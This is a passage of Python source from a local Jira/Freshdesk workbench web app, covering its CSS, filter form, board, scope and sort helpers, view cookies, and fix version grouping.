    <select>'s <option> list can only ever hold plain text, so the exact
    colored SVG icon shown in the Items list table can't render inside one;
    this is a small custom listbox instead, see _icon_select_editor_html. */
    .icon-select {{ position: relative; }}
    .icon-select-trigger {{
      display: flex; align-items: center; gap: 6px; width: 100%; box-sizing: border-box;
      padding: 6px 8px; border: 1px solid #8885; border-radius: 4px;
      background: Field; color: FieldText; cursor: pointer; font: inherit; text-align: left;
    }}
    /* A native <select> (Status/Component/...) always shows its own
    dropdown-arrow affordance -- without this, this custom widget's own
    trigger looked like a plain button/label with no visual hint that
    clicking it opens a list of choices. Left off the compact Items-list
    variant below (.icon-select-cell) on purpose -- Type/Priority/
    Assignee's triggers are already tight on space, icon-only or icon-
    plus-a-couple-characters, and this would read as clutter there. */
    .icon-select-trigger::after {{ content: "\\25be"; margin-left: auto; opacity: 0.6; flex-shrink: 0; }}
    .icon-select-cell .icon-select-trigger::after {{ display: none; }}
    .icon-select-menu {{
      display: none; position: absolute; top: 100%; left: 0; z-index: 20; margin-top: 2px;
      background: Canvas; border: 1px solid #8885; border-radius: 6px; box-shadow: 0 4px 12px #0004;
      min-width: 180px; max-height: 240px; overflow-y: auto;
    }}
    .icon-select-menu.open {{ display: block; }}
    .icon-select-option {{ display: flex; align-items: center; gap: 6px; padding: 6px 10px; cursor: pointer; white-space: nowrap; }}
    .icon-select-option:hover {{ background: #8882; }}
    .icon-select-option.selected {{ font-weight: 600; }}
    /* Compact variant for the Items list table -- the Detail page's
    field-sized trigger button would make every row noticeably taller. */
    .icon-select-cell form {{ margin: 0; }}
    .icon-select-cell .icon-select-trigger {{
      /* max-width + overflow: hidden on the TRIGGER itself, not the td --
      Type's own label (e.g. "Sub-task") can be wider than its narrow
      column, and the td's own overflow can't clip it without also
      clipping the open dropdown menu below (a sibling, not a descendant
      of this button, so it's unaffected by this rule). Without this, a
      long label spills visibly into the Key column next to it. */
      width: auto; max-width: 100%; padding: 2px 4px; border: none; background: transparent;
      overflow: hidden;
    }}
    .icon-select-cell .icon-select-trigger:hover {{ background: #8882; border-radius: 4px; }}
    /* Same compactness treatment for the other row-level field editors
    (Status/Component/Summary/Assignee/fixVersions) -- the Detail page's
    roomy field-sized inputs would make every row noticeably taller. */
    .row-field-cell form {{ margin: 0; }}
    .row-field-cell select, .row-field-cell input[type="text"], .row-field-cell .icon-select-trigger {{
      width: 100%; box-sizing: border-box; padding: 2px 4px; border: 1px solid transparent; background: transparent;
    }}
    .row-field-cell select:hover, .row-field-cell input[type="text"]:hover, .row-field-cell .icon-select-trigger:hover {{
      border-color: #8885;
    }}
    .row-field-cell select:focus, .row-field-cell input[type="text"]:focus {{ border-color: #8885; background: Field; }}
    .resolution-picker {{ display: block; margin-top: 4px; }}
    /* The Items list's one unified dropdown (Type/Priority/Status/
    Component/Assignee/Fix Version all use this, single- or multi-select
    -- see _pill_select_row_trigger_html/PILL_SELECT_SCRIPT), replacing
    what used to be four different widget implementations. Deliberately
    a <div role="button">, not a real <button>, for the trigger -- a
    multi-select's own pills each carry a real removable "x", and a
    <button> can never legally contain another <button>/interactive
    control (see jiraWbPillRemove's own docstring). */
    .pill-select {{ position: relative; }}
    .pill-select-trigger {{
      display: flex; align-items: center; gap: 4px; flex-wrap: wrap; width: 100%; box-sizing: border-box;
      min-height: 1.6em; padding: 4px 8px; border: 1px solid #8885; border-radius: 4px;
      background: Field; color: FieldText; cursor: pointer;
    }}
    .pill-select-trigger::after {{ content: "\\25be"; margin-left: auto; opacity: 0.6; flex-shrink: 0; }}
    /* The Items list's row triggers (both compact icon-only cells and the
    wider Status/Component/Fix Version ones) drop the dropdown-chevron
    affordance entirely -- no visible "combo box" cue at all, just the
    pill(s); clicking anywhere on them opens the selection menu directly. */
    .pill-select-cell .pill-select-trigger::after, .pill-select-row-cell .pill-select-trigger::after {{ display: none; }}
    .pill-select-pills {{ display: flex; align-items: center; gap: 4px; flex-wrap: wrap; min-width: 0; }}
    .pill-select-pills .pill {{ display: inline-flex; align-items: center; gap: 4px; margin-right: 0; }}
    .pill-select-empty {{ opacity: 0.5; }}
    .pill-remove {{
      display: inline-flex; align-items: center; justify-content: center; width: 1.1em; height: 1.1em;
      margin-left: 2px; border-radius: 50%; cursor: pointer; opacity: 0.6; line-height: 1;
    }}
    .pill-remove:hover {{ opacity: 1; background: #8884; }}
    .pill-select-menu {{
      display: none; position: absolute; top: 100%; left: 0; z-index: 20; margin-top: 2px;
      background: Canvas; border: 1px solid #8885; border-radius: 6px; box-shadow: 0 4px 12px #0004;
      min-width: 220px; max-width: 340px;
    }}
    .pill-select-menu.open {{ display: block; }}
    .pill-select-filter {{
      display: block; width: 100%; box-sizing: border-box; padding: 6px 8px; border: none;
      border-bottom: 1px solid #8885; background: Canvas; color: FieldText;
    }}
    .pill-select-options {{ max-height: 240px; overflow-y: auto; }}
    .pill-select-option {{
      display: flex; align-items: center; gap: 6px; padding: 6px 10px; cursor: pointer; white-space: nowrap;
      border-left: 3px solid transparent;
    }}
    .pill-select-option:hover {{ background: #8882; }}
    /* No checkbox (see _pill_select_options_template_html) -- selection is
    an accent-colored left bar plus a matching checkmark at the row's own
    trailing edge instead, so it reads at a glance rather than needing the
    bold weight alone to be noticed. border-left is reserved (transparent)
    on every row, selected or not, so gaining the color never shifts the
    row's own content sideways. */
    .pill-select-option.selected {{ font-weight: 600; border-left-color: #2563eb; }}
    .pill-select-option.selected::after {{ content: "\\2713"; margin-left: auto; padding-left: 12px; color: #2563eb; }}
    /* Fix Version's Released/Unreleased section headers (see
    fix_version_groups_for) -- matching Jira's own grouped Fix Version
    dropdown look. */
    .pill-select-group-header {{
      padding: 6px 10px 2px; font-size: 0.75em; font-weight: 700; text-transform: uppercase;
      letter-spacing: 0.03em; opacity: 0.6;
    }}
    .pill-select-group-header:not(:first-child) {{ margin-top: 4px; padding-top: 8px; border-top: 1px solid #8883; }}
    /* Compact variant for the Items list table -- same reasoning as
    .icon-select-cell/.row-field-cell above. */
    .pill-select-cell form, .pill-select-row-cell form {{ margin: 0; }}
    .pill-select-cell .pill-select-trigger {{
      width: auto; max-width: 100%; padding: 2px 4px; border: none; background: transparent; min-height: 0;
    }}
    .pill-select-row-cell .pill-select-trigger {{ padding: 2px 4px; border-color: transparent; background: transparent; }}
    .pill-select-cell .pill-select-trigger:hover, .pill-select-row-cell .pill-select-trigger:hover {{
      background: #8882; border-radius: 4px;
    }}
    .swimlane-header td {{ background: #8882; font-weight: 700; padding: 6px 8px; cursor: pointer; user-select: none; }}
    .swimlane-header td::before {{ content: "\\25be  "; }}
    .swimlane-header.collapsed td::before {{ content: "\\25b8  "; }}
    .new-issue-fab {{
      display: inline-flex; align-items: center; justify-content: center; width: 36px; height: 36px;
      border-radius: 50%; background: #2563eb; color: #fff; font-size: 1.5em; line-height: 1;
      text-decoration: none; margin-top: 12px;
    }}
    .new-issue-fab:hover {{ background: #1d4ed8; }}
    /* flash-success/flash-error render as plain text elsewhere on
    purpose (this app's default is to add styling only when it earns its
    keep) -- warning gets a real accent because it's specifically the
    "created, but you can't see it from here" case, meant to catch the
    eye and invite a click through to the item, not just confirm a
    routine save. */
    .flash-warning {{
      border-left: 3px solid #d97706; background: #fef3c7; padding: 6px 10px; color: #92400e;
    }}
    .flash-warning a {{ color: inherit; font-weight: 600; }}
    .new-issue-fab-small {{
      display: inline-flex; align-items: center; justify-content: center; width: 20px; height: 20px;
      border-radius: 50%; background: #2563eb; color: #fff; font-size: 0.9em; line-height: 1;
      text-decoration: none; vertical-align: middle;
    }}
    .new-issue-fab-small:hover {{ background: #1d4ed8; }}
    tr[draggable="true"] {{ cursor: grab; }}
    tr[draggable="true"]:active {{ cursor: grabbing; }}
    .avatar-circle {{
      display: inline-flex; align-items: center; justify-content: center; flex-shrink: 0;
      width: 22px; height: 22px; border-radius: 50%; color: #fff; font-size: 0.65em; font-weight: 700;
    }}
    img.avatar-circle {{ display: inline-block; object-fit: cover; }}
    .avatar-unassigned {{ background: #8888; }}
    .btn-spinner {{
      display: inline-block; width: 0.8em; height: 0.8em; margin-right: 0.4em;
      border: 2px solid currentColor; border-right-color: transparent; border-radius: 50%;
      vertical-align: -0.15em; animation: jira-wb-spin 0.7s linear infinite;
    }}
    @keyframes jira-wb-spin {{ to {{ transform: rotate(360deg); }} }}
    .sync-status {{ font-size: 0.8em; opacity: 0.75; padding: 4px 10px; }}
    .sync-status a {{ color: inherit; font-weight: 600; }}
    .sync-status.sync-error {{ color: #b45309; opacity: 1; }}
  </style>
</head>
<body>
  <input type="checkbox" id="sidebar-collapsed">
  {wrapper_open}
    <aside class="sidebar">
      <label for="sidebar-collapsed" class="sidebar-toggle" title="Collapse/expand sidebar">☰</label>
      <div class="sidebar-inner">
        <nav class="sidebar-nav">
          {nav_link("/", "items", "Items")}
          {nav_link("/roadmap", "roadmap", "Roadmap")}
          {nav_link("/meta", "meta", "Meta")}
          {nav_link("/assistant", "assistant", "Assistant")}
        </nav>
        {'<div id="sync-status" class="sync-status" hidden></div>' if _sync_status_enabled.get() else ""}
        {_goto_section(form_wrapped)}
        {sidebar_extra}
      </div>
    </aside>
    <main class="content">
{body}
    </main>
  </{wrapper_tag}>
  {SYNC_STATUS_SCRIPT if _sync_status_enabled.get() else ""}
</body>
</html>
"""


def _options_html(options: list[str], current: str) -> str:
    html_options = ['<option value=""' + (" selected" if not current else "") + ">(any)</option>"]
    for option in options:
        selected = " selected" if option == current else ""
        html_options.append(f'<option value="{html.escape(option)}"{selected}>{html.escape(option)}</option>')
    return "".join(html_options)


def _clear_field_url(query: dict[str, Any], field: str) -> str:
    """Current query with just `field` removed -- everything else
    (other filters, sort/dir) preserved, so clearing one field doesn't
    reset the rest."""
    params = {key: value for key, value in query.items() if key != field and value}
    return f"/?{urlencode(params, doseq=True)}"


def _checkbox_field(
    label: str,
    name: str,
    options: list[tuple[str, int]],
    selected: list[str],
    query: dict[str, Any],
    extra: str = "",
    force_open: bool = False,
) -> str:
    """A Jira-style "Basic filter" field: a chip that expands into a
    checkbox list with per-value counts, badge-tallying how many are
    currently selected -- mirrors the reference screenshot's Status/Work
    type/Components fields, rather than a free-text input. `extra` is an
    optional bit of field-specific markup (e.g. Fix version's "show
    released" toggle) rendered between the clear link and the checkboxes.

    Stays closed by default even with a selection already made -- only the
    badge count shows until you actually click it open -- except when
    `force_open` says otherwise: a control that submits the form from
    inside here (like the "show released" checkbox) reloads the whole page,
    and the freshly-rendered <details> would otherwise snap shut again,
    undoing the very thing you just clicked open to look at."""
    open_attr = " open" if force_open else ""
    selected_lower = {value.strip().lower() for value in selected}
    badge = f'<span class="badge">{len(selected)}</span>' if selected else ""
    clear_link = (
        f'<a href="{_clear_field_url(query, name)}" class="clear-field-link">Clear {html.escape(label.lower())}</a>'
        if selected
        else ""
    )
    rows = []
    for value, count in options:
        checked = " checked" if value.strip().lower() in selected_lower else ""
        # "_unassigned" is sync.py's real on-disk sentinel for "no
        # component" (see component_slug) -- a valid, submittable filter
        # value, but not something to print raw; every other filter field
        # this can't happen for (status/assignee/etc. always have a name).
        display = "(unassigned)" if value == "_unassigned" else value
        rows.append(
            f'<label class="checkbox-row"><input type="checkbox" name="{name}" value="{html.escape(value)}"{checked}>'
            f' {html.escape(display)}<span class="count">{count}</span></label>'
        )
    return f"""
    <details class="filter-field"{open_attr}>
      <summary>{html.escape(label)}{badge}</summary>
      <div class="checklist">
        {clear_link}
        {extra}
        {"".join(rows)}
      </div>
    </details>
    """


# The Items page's own filter <form> (see _filter_form) -- the sidebar's
# Board/Scope selects live in <aside>, physically outside that form's DOM
# subtree (page()'s own template keeps <aside> and <main> as siblings),
# so they use HTML5's form="..." attribute to submit as part of it anyway
# rather than needing their own separate (and value-losing) form.
ITEMS_FILTER_FORM_ID = "items-filter-form"

# Same form="..." cross-DOM-subtree pattern as ITEMS_FILTER_FORM_ID above --
# every row's own bulk-select checkbox lives inside the items table, well
# outside the <form id="bulk-edit-form"> element itself (rendered once,
# above the table, see _bulk_edit_bar_html), and still submits as part of
# it via this id.
BULK_EDIT_FORM_ID = "bulk-edit-form"

# A synthetic "board" -- not a real Jira board, not even a user-defined
# local board (metadata.py's add_local_board, which still matches by real
# field values) -- selecting it filters to whatever currently has a local
# shadow (view.py's modified_issue_keys), bypassing real board-membership
# matching entirely. Deliberately excluded from sections_mode/swimlane
# grouping (server.py's render_items_page, _board_scope_section): "modified"
# isn't a real board with an Active/Backlog split, so it always renders as
# one flat list -- picking it forces swimlane off and hides the Scope
# select rather than leaving either as an inert, confusing control.
MODIFIED_BOARD_NAME = "Modified Items"

# Remembers the last filter/sort/swimlane state *per board* (including the
# no-board-selected case, keyed by "") -- read back both on a bare "/" nav
# (plain reload) and whenever the board itself changes (the sidebar's Board
# <select> resubmits the whole filter form, carrying the *previous* board's
# other filter values along with it; those are stale for the newly picked
# board, so this swaps in whatever was last used for that board instead of a
# single global "last view"). config.toml's saved [view] defaults still win
# on a genuinely first-ever visit (no cookie at all yet) -- this is a
# per-browser "last view per board", not a replacement for the cross-
# interface "saved default" /save-filter already writes to config.toml.
# JSON-encoded: {"current_board": "<board or "">", "per_board": {"<board>":
# "<urlencoded query string, without the board field itself>"}}.
LAST_VIEW_COOKIE = "jira_wb_last_view"


def _load_view_cookie(request: Request) -> dict[str, Any]:
    raw = request.cookies.get(LAST_VIEW_COOKIE)
    empty: dict[str, Any] = {"current_board": None, "per_board": {}}
    if not raw:
        return empty
    try:
        data = json.loads(raw)
    except ValueError:
        # Also covers an old-format cookie from before this per-board
        # scheme (a bare query string, not JSON) -- treated as "no cookie
        # yet" rather than crashing; the very next request re-establishes
        # it in the new shape.
        return empty
    if not isinstance(data, dict):
        return empty
    current_board = data.get("current_board")
    per_board = data.get("per_board")
    return {
        "current_board": current_board if isinstance(current_board, str) else None,
        "per_board": (
            {k: v for k, v in per_board.items() if isinstance(k, str) and isinstance(v, str)}
            if isinstance(per_board, dict)
            else {}
        ),
    }


def _fields_from_query_string(query_string: str) -> dict[str, Any]:
    """Splits a stored (or incoming) urlencoded query string back into the
    same field shape items_page's own params take -- shared by every place
    that restores a remembered view (bare-nav cookie restore, and a
    board-change swapping in that new board's own last-remembered filters)."""
    parsed = parse_qs(query_string, keep_blank_values=True) if query_string else {}

    def values(name: str) -> list[str]:
        return parsed.get(name, [])

    def value(name: str, default: str = "") -> str:
        found = parsed.get(name)
        return found[0] if found else default

    return {
        "project": values("project"),
        "status": values("status"),
        "component": values("component"),
        "fixVersion": values("fixVersion"),
        "assignee": values("assignee"),
        "pattern": value("pattern"),
        "active": value("active", "1"),
        "board_scope": value("board_scope"),
        "swimlane": value("swimlane"),
        "show_released": value("show_released"),
        "show_archived": value("show_archived"),
        "sort": value("sort"),
        "dir": value("dir", "desc"),
    }


def _board_scope_section(query: dict[str, Any], boards: list[str]) -> str:
    """Items-page-only sidebar content -- Board/Scope/Swimlane; the natural
    home for whatever other view-level (not item-level) controls get added
    later (saved views, project switcher, etc.), which is exactly why this
    is its own section rather than folded into the filter chips. Nested in
    a <details> so it can fold away on its own independent of the whole
    sidebar's collapse (see page()'s #sidebar-collapsed checkbox).

    All three submit on change (the one deliberate bit of JavaScript in
    this whole page, everything else here is JS-free by design) -- unlike
    the checkbox filter fields, where you usually want to tick several
    values before applying, a single-value dropdown reads as "pick one and
    it takes effect immediately"; requiring a separate Apply click here was
    confusing (looked like changing it did nothing)."""
    board_value = query.get("board") or ""
    board_scope = query.get("board_scope") or ""
    swimlane_value = query.get("swimlane") or "none"
    swimlane_options_html = "".join(
        f'<option value="{mode}"{" selected" if mode == swimlane_value else ""}>{mode.capitalize()}</option>'
        for mode in SWIMLANE_MODES
    )
    # The synthetic "Modified Items" board (MODIFIED_BOARD_NAME) has no
    # real Active/Backlog split and no grouping axis -- Scope/Swimlane
    # would just be inert controls for it, so they're hidden entirely
    # rather than left selectable-but-meaningless.
    scope_and_swimlane_html = ""
    if board_value != MODIFIED_BOARD_NAME:
        scope_and_swimlane_html = f"""
      <div class="sidebar-section">
        <label for="sidebar-board-scope">Scope</label>
        <select name="board_scope" id="sidebar-board-scope" form="{ITEMS_FILTER_FORM_ID}" onchange="this.form.submit()">
          <option value="">(any scope)</option>
          <option value="active" {"selected" if board_scope == "active" else ""}>Active</option>
          <option value="backlog" {"selected" if board_scope == "backlog" else ""}>Backlog</option>
        </select>
      </div>
      <div class="sidebar-section">
        <label for="sidebar-swimlane">Swimlane</label>
        <select name="swimlane" id="sidebar-swimlane" form="{ITEMS_FILTER_FORM_ID}" onchange="this.form.submit()">{swimlane_options_html}</select>
      </div>
        """
    return f"""
    <details open>
      <summary>View</summary>
      <div class="sidebar-section">
        <label for="sidebar-board">Board</label>
        <select name="board" id="sidebar-board" form="{ITEMS_FILTER_FORM_ID}" onchange="this.form.submit()">{_options_html(boards, board_value)}</select>
      </div>
      {scope_and_swimlane_html}
    </details>
    """


def _find_board_entry(jira_dir: Path, project: str, board_name: str) -> dict[str, Any] | None:
    cache = load_boards(jira_dir, project)
    boards = (cache or {}).get("boards") if cache else None
    if not isinstance(boards, list):
        return None
    for board in boards:
        if isinstance(board, dict) and str(board.get("name") or "") == board_name:
            return board
    return None


def _patch_board_order(
    jira_dir: Path,
    project: str,
    board_name: str,
    key: str,
    *,
    target_scope: str,
    before_key: str | None,
    after_key: str | None = None,
) -> None:
    """Keeps the locally cached meta/<project>/boards.json honest right
    after a live drag-drop/scope-move write to Jira succeeds, instead of
    only on the next manual `jira-wb meta refresh --boards` -- the real
    Jira write already happened by the time this runs; this is pure local
    bookkeeping so the very next page load shows the move, not stale state.
    """
    cache = load_boards(jira_dir, project)
    boards = (cache or {}).get("boards") if cache else None
    if not isinstance(boards, list):
        return
    for board in boards:
        if not isinstance(board, dict) or str(board.get("name") or "") != board_name:
            continue
        backlog_keys = [k for k in (board.get("backlogKeys") or []) if k != key]
        board_keys = [k for k in (board.get("boardKeys") or []) if k != key]
        target_list = backlog_keys if target_scope == "backlog" else board_keys
        if before_key and before_key in target_list:
            target_list.insert(target_list.index(before_key), key)
        elif after_key and after_key in target_list:
            target_list.insert(target_list.index(after_key) + 1, key)
        else:
            target_list.append(key)
        board["backlogKeys"] = backlog_keys
        board["boardKeys"] = board_keys
        write_json(boards_path(jira_dir, project), cache)
        from . import db as _db

        _db.recompute_board_membership(jira_dir)
        return


def _clear_all_url(query: dict[str, Any]) -> str:
    # Sort/dir are view state, not a filter -- kept so "start over on
    # filters" doesn't also scramble whatever column you had sorted.
    params = {key: query[key] for key in ("sort", "dir") if query.get(key)}
    return f"/?{urlencode(params, doseq=True)}"


def _field_counts_all_sources(
    jira_dir: Path, config: WorkbenchConfig, column: str, **kwargs: Any
) -> list[tuple[str, int]]:
    """field_counts, merged across the default Jira source and every
    configured Freshdesk source -- without this, the sidebar's Project/
    Status/Component/Assignee checklists could never offer a Freshdesk
    value (e.g. the "FRESHDESK" pseudo-project, or one of Freshdesk's own
    Open/Pending/Resolved/Closed statuses) to filter on at all, since
    field_counts defaults to the Jira source alone. Safe to call
    unconditionally with a `projects` scope that happens to name a Jira
    project (or vice versa) -- the other source's query just returns no
    rows for a project name it doesn't have, same "safe superset" pattern
    _items_where_clause already relies on elsewhere in db.py."""
    from .db import field_counts

    merged: dict[str, int] = {}
    # Per project: shadowed items' effective components are re-derived.
    for name, count in field_counts(jira_dir, column, component_field=config.component_fields_by_project(), **kwargs):
        merged[name] = merged.get(name, 0) + count
    for freshdesk_source in config.freshdesk_sources:
        try:
            rows = field_counts(jira_dir, column, source_slug=freshdesk_source.slug, **kwargs)
        except LookupError:
            continue
        for name, count in rows:
            merged[name] = merged.get(name, 0) + count
    return sorted(merged.items())


def _board_projects_all_sources(jira_dir: Path, config: WorkbenchConfig, board: str) -> set[str]:
    """distinct_projects_for_board, unioned across the default Jira source
    and every configured Freshdesk source -- a local board can hold Jira
    issues and Freshdesk tickets together, and scoping the filter options
    to the Jira source's projects alone would drop "FRESHDESK" (and so
    every Freshdesk ticket's status/component/assignee) from them."""
    from .db import distinct_projects_for_board

    projects = set(distinct_projects_for_board(jira_dir, board))
    for freshdesk_source in config.freshdesk_sources:
        try:
            projects |= distinct_projects_for_board(jira_dir, board, source_slug=freshdesk_source.slug)
        except LookupError:
            continue
    return projects


def _filter_form(jira_dir: Path, config: WorkbenchConfig, query: dict[str, Any], allowed_version_names: set[str]) -> str:
    # Straight SQL GROUP BY counts instead of materializing/JSON-decoding
    # every indexed item to count them in Python -- project/status/
    # component/assignee are all plain promoted columns with no per-request
    # re-resolution concern (unlike fixVersion, see below).
    project_counts = _field_counts_all_sources(jira_dir, config, "project")
    project_field = _checkbox_field("Project", "project", project_counts, query["project"], query)

    # Status/Component/Fix version/Assignee are all scoped to whichever
    # project(s) are currently selected -- no point offering a status,
    # component, version, or assignee that doesn't occur anywhere in the
    # selected project(s); it can't match anything. Unscoped (shows every
    # value across every synced project) when no project filter is set yet.
    selected_projects_lower = {value.strip().lower() for value in query["project"]}
    # A selected board narrows this the same way an explicit Project
    # checkbox would, even when no checkbox is actually ticked -- picking
    # "SAT board" (which only ever matches SAT issues) used to still show
    # every other synced project's statuses/components/assignees, because
    # this only ever looked at the Project checkboxes, never at the board.
    # That's especially easy to hit now that switching to a never-before-
    # seen board resets the Project checkboxes to empty (see items_page's
    # per-board "clean slate"), leaving them empty on every later visit to
    # that same board too, once the empty selection gets remembered in the
    # per-board cookie.
    board = str(query.get("board") or "")
    if selected_projects_lower:
        scoped_projects = [name for name, _count in project_counts if name.strip().lower() in selected_projects_lower]
    elif board:
        scoped_projects = sorted(_board_projects_all_sources(jira_dir, config, board))
    else:
        scoped_projects = None
    project_scope = {"projects": scoped_projects} if scoped_projects else {}
    status_field = _checkbox_field(
        "Status", "status", _field_counts_all_sources(jira_dir, config, "status", **project_scope), query["status"], query
    )
    component_field = _checkbox_field(
        "Component",
        "component",
        _field_counts_all_sources(jira_dir, config, "component", empty_bucket="_unassigned", **project_scope),
        query["component"],
        query,
    )
    # fixVersion can't be a raw GROUP BY on the stored column the way the
    # fields above are: it must stay re-resolved against the *current*
    # versions cache (a version can be renamed after this item's last
    # reindex without the issue itself changing -- see
    # resolve_fix_version_names), so a stale stored name is never trusted
    # for counting. Fetches the (project-scoped, so still small) enriched
    # item list instead and counts off that, same computation as before
    # this function moved everything else to SQL.
    fix_version_items = filtered_manifest_items(
        jira_dir, config.component_fields_by_project(), field_filters={"project": scoped_projects} if scoped_projects else None
    )
    # Same policy as the TUI's version picker: archived versions never
    # show, released ones are hidden unless the "show released" toggle is
    # on -- assigning new work to an already-shipped version is unusual
    # enough to want a deliberate second step. allowed_version_names is
    # precomputed in the route (it needs the real versions cache, not just
    # what's on currently-synced items) via view.py's version_options, the
    # same helper the TUI's picker itself calls. A version that's already
    # checked stays visible even if the toggle would otherwise hide it, so
    # switching the toggle off never silently un-submits your selection.
    selected_versions_lower = {value.strip().lower() for value in query["fixVersion"]}
    fix_version_options = [
        (name, count)
        for name, count in distinct_field_values(fix_version_items, "fixVersion")
        if name.strip().lower() in allowed_version_names or name.strip().lower() in selected_versions_lower
    ]
    show_released_checked = "checked" if query.get("show_released") == "1" else ""
    version_toggle = f"""
    <label class="checkbox-row" title="Also list versions Jira already shows as Released (archived versions never show, matching Jira's own Fix Version picker)">
      <input type="checkbox" name="show_released" value="1" {show_released_checked} onchange="this.form.submit()"> Show released versions
    </label>
    """
    fix_version_field = _checkbox_field(
        "Fix version",
        "fixVersion",
        fix_version_options,
        query["fixVersion"],
        query,
        extra=version_toggle,
        force_open=query.get("show_released") == "1",
    )
    assignee_counts = _field_counts_all_sources(jira_dir, config, "assignee", **project_scope)
    # "(assigned)" first: anything with an assignee, whoever it is (the
    # existing "(none)" bucket is its unassigned counterpart).
    assigned_total = sum(count for name, count in assignee_counts if name != VIRTUAL_NONE)
    assignee_field = _checkbox_field(
        "Assignee",
        "assignee",
        [(VIRTUAL_ASSIGNED, assigned_total), *assignee_counts],
        query["assignee"],
        query,
    )
    pattern = html.escape(query.get("pattern") or "")
    active_checked = "checked" if query.get("active", "1") == "1" else ""
    show_archived_checked = "checked" if query.get("show_archived") == "1" else ""
    sort_value = html.escape(query.get("sort") or "")
    dir_value = html.escape(query.get("dir") or "desc")
    # The synthetic Modified Items board always shows every locally
    # modified item regardless of active/archived status (see
    # items_page's own MODIFIED_BOARD_NAME branch) -- these two checkboxes
    # would have no effect there, so they're hidden rather than left
    # sitting on the page implying a filter that isn't actually applied,
    # the same reasoning _board_scope_section already hides Scope/Swimlane
    # for this board.
    active_archived_toggles = (
        ""
        if query.get("board") == MODIFIED_BOARD_NAME
        else f"""
      <label title="Hide issues whose status is Done/Closed (anything Jira categorizes as a 'done' status)">
        <input type="checkbox" name="active" value="1" {active_checked}> Active only
      </label>
      <label title="An item counts as archived if any of its own fix versions or its component is itself archived -- hidden by default, same as Done/Closed items">
        <input type="checkbox" name="show_archived" value="1" {show_archived_checked}> Show archived items
      </label>
      """
    )
    return f"""
    <form method="get" id="{ITEMS_FILTER_FORM_ID}" class="filters">
      <input name="pattern" value="{pattern}" placeholder="Search key, summary, status, type" style="flex: 1; min-width: 240px;">
      {project_field}
      {status_field}
      {component_field}
      {fix_version_field}
      {assignee_field}
      {active_archived_toggles}
      <input type="hidden" name="sort" value="{sort_value}">
      <input type="hidden" name="dir" value="{dir_value}">
      <button type="submit" title="Reload the list using the project/status/component/etc. selections above">Apply filters</button>
      <button type="submit" formmethod="post" formaction="/save-filter" title="Write the current selections to config.toml as the default view everywhere">Save as default filter</button>
      <a href="{_clear_all_url(query)}" class="button-link" title="Remove every filter below (search, project, status, component, fix version, assignee, active-only, archived, board, scope, swimlane)">Clear all filters</a>
      <a href="/" class="button-link" title="Discard the selections above and reload using the saved default filter">Reset to saved default filter</a>
    </form>
    """


# Column label -> item dict field, for click-to-sort headers (reuses the
# same sort_items_for_swimlane the TUI's own click-to-sort columns use, so
# priority sorts by real urgency rank rather than alphabetically).
COLUMN_SORT_FIELDS: dict[str, str] = {
    "Key": "key",
    "Status": "status",
    "Component": "component",
    "Summary": "summary",
    "Pr": "priority",
    "Assignee": "assignee",
    "Fix version": "fixVersion",
}


def _sort_header(label: str, query: dict[str, Any]) -> str:
    field = COLUMN_SORT_FIELDS.get(label)
    if field is None:
        return f"<th>{html.escape(label)}</th>"
    current_sort = query.get("sort", "")
    current_dir = query.get("dir", "desc")
    # Descending first, matching the list's own default order (latest
    # first) -- clicking an unsorted column shouldn't feel like it jumped
    # to the "wrong end" of that default. Only the second click on the
    # *same* already-descending column flips to ascending.
    next_dir = "asc" if current_sort == field and current_dir == "desc" else "desc"
    # doseq=True so a list-valued field (project/status/component/...)
    # round-trips as repeated params (?status=A&status=B), not one
    # comma/str-joined value -- query's list fields come straight from
    # FastAPI's own Query(...)/Form(...) list parsing.
    params = {key: value for key, value in query.items() if key not in ("sort", "dir") and value}
    params["sort"] = field
    params["dir"] = next_dir
    indicator = (" ▼" if current_dir == "desc" else " ▲") if current_sort == field else ""
    return f'<th><a href="/?{urlencode(params, doseq=True)}">{html.escape(label)}{indicator}</a></th>'


def fix_version_groups(jira_dir: Path, project: str, observed_versions: set[str]) -> list[tuple[str, list[str]]]:
    """Fix Version names for `project`, grouped into "Released"/
    "Unreleased" sections -- matching Jira's own Fix Version dropdown look
    -- shared by the Items list's own per-project cached wrapper
    (render_items_page's fix_version_groups_for) and the Detail page's
    fixVersions editor (_field_editor_html), so the two widgets always
    offer the exact same options the exact same way. Archived versions are
    always excluded -- archiving is what actually removes a version from
    Jira's own picker for good.

    `observed_versions` -- every fixVersion value actually assigned to one
    of this project's own synced items -- covers a version this project's
    issues carry but that's missing from the refreshed versions cache
    entirely (deleted in Jira after being assigned, or the cache is simply
    stale), same "extend with observed" safety net every other field's
    template already uses, bucketed into Unreleased since there's no
    released/archived signal available for it here. Excludes anything
    that's actually a known ARCHIVED version, though -- regression: an
    issue can still carry an archived version as its own current
    fixVersions value, and this fallback used to reinstate it into the
    Unreleased group just because it wasn't in the (already
    archived-filtered) known set, defeating the "archived versions are
    always excluded" rule above for the one case that rule exists to
    cover."""
    all_versions = [version for version in normalize_versions(load_versions(jira_dir, project)) if isinstance(version, dict)]
    versions = [version for version in all_versions if not is_archived_version(version)]
    released_names = sorted({version_name(version).strip() for version in versions if version.get("released")} - {""})
    unreleased_names = sorted(
        {version_name(version).strip() for version in versions if not version.get("released")} - {""}
    )
    archived_lower = {version_name(version).strip().lower() for version in all_versions if is_archived_version(version)}
    known_lower = {name.strip().lower() for name in (*released_names, *unreleased_names)}
    extra = sorted(
        value
        for value in observed_versions
        if value.strip().lower() not in known_lower and value.strip().lower() not in archived_lower
    )
    groups: list[tuple[str, list[str]]] = []
    if released_names:
        groups.append(("Released", released_names))
    if unreleased_names or extra:
        groups.append(("Unreleased", [*unreleased_names, *extra]))
    return groups


# Deliberately plain native <select>s/<option>s here, not the pill-select
# widget every per-row/Detail-page editor now uses -- this bar edits N
# items at once, not one row's own current value, so there's no single
# "current pill" to show and no per-project single/multi distinction to
# honor client-side (post_bulk_fields resolves that per item, server-side,
# from whichever selected items actually get updated). Matches how the
# Meta pages' own bulk-ish admin forms are built (plain controls), not the
# Items-list-row/Detail-page editors this app already unified separately.
#
# One field-select + one value control + one Apply button -- not five
# independent (field, value, button) rows -- since exactly one field is
# ever changed by one Apply click; every field's own value control is
# still rendered (so switching the field dropdown is instant, no
# server round-trip) but only the one matching the dropdown's current
# value is visible at a time (jiraWbBulkFieldChanged). The whole bar
# itself stays hidden (see .bulk-edit-bar's own CSS) until at least one
# row is actually checked -- jiraWbBulkUpdateCount reveals it.
def _bulk_edit_bar_html(
    *,
    status_options: list[str],
    done_statuses: list[str],
    resolution_options: list[str],
    priority_options: list[str],
